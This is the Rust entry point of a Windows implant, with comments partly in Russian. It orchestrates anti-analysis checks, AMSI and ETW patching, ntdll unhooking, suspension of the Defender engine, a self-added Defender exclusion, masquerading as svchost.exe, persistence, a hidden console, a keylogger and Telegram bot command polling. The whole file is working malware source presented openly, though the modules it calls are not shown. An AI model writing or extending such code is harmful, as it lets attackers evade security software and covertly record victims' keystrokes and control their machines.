#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // 1. anti-analysis gate
    if !core::defense::safe_to_run() { return; }

    // 2. patch AMSI + ETW + hide threads
    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
    }

    // 3. NEW: unhook ntdll — снимает inline hooks Defender на Nt* функциях
    unsafe { core::defense::unhook_ntdll(); }

    // 4. NEW: suspend MsMpEng.exe — останавливает движок Defender
    core::defense::suspend_defender_engine();

    // 5. NEW: add exclusion для своего пути — Defender не сканит имплант
    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    // 6. process protection
    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    // 7. persistence
    features::persist::setup_persistence();

    // 8. hide console
    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    // 9. keylogger
    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl);

    // 10. TG bot poll
    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
